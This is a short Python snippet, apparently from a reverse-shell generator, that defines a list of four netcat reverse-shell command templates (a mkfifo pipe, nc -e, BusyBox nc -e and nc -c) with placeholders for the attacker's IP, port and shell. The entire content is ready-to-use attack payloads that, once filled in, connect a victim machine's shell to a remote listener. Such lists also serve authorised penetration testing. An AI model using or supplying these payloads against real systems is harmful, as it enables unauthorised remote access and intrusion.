nc_payloads = [
    ("mkfifo", "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f | <SHELL> -i 2>&1 | nc <IP> <PORT> >/tmp/f"),
    ("nc -e", "nc <IP> <PORT> -e <SHELL>"),
    ("BusyBox nc -e", "busybox nc <IP> <PORT> -e <SHELL>"),
    ("nc -c", "nc -c <SHELL> <IP> <PORT>")
]